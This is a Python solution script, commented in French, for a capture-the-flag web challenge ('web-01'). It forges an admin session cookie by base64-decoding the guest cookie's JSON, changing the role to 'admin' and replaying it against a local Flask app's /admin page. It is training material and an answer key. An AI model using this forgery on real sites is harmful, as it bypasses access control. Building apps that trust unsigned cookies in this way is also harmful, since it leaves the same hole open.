"""Solution web-01 : forge un cookie admin. Lance depuis ce dossier : python3 solve.py"""
import base64
import json

from app import app

client = app.test_client()

# 1. Récupérer le cookie d'invité
r = client.get("/")
cookie = r.headers["Set-Cookie"].split("session=")[1].split(";")[0]
print("Cookie reçu     :", cookie)
print("Cookie décodé   :", base64.b64decode(cookie).decode())

# 2. Modifier le rôle puis ré-encoder
data = json.loads(base64.b64decode(cookie))
data["role"] = "admin"
forged = base64.b64encode(json.dumps(data).encode()).decode()
print("Cookie forgé    :", forged)

# 3. Rejouer la requête avec le cookie forgé
client.set_cookie("session", forged)
print("Réponse /admin  :", client.get("/admin").get_data(as_text=True))
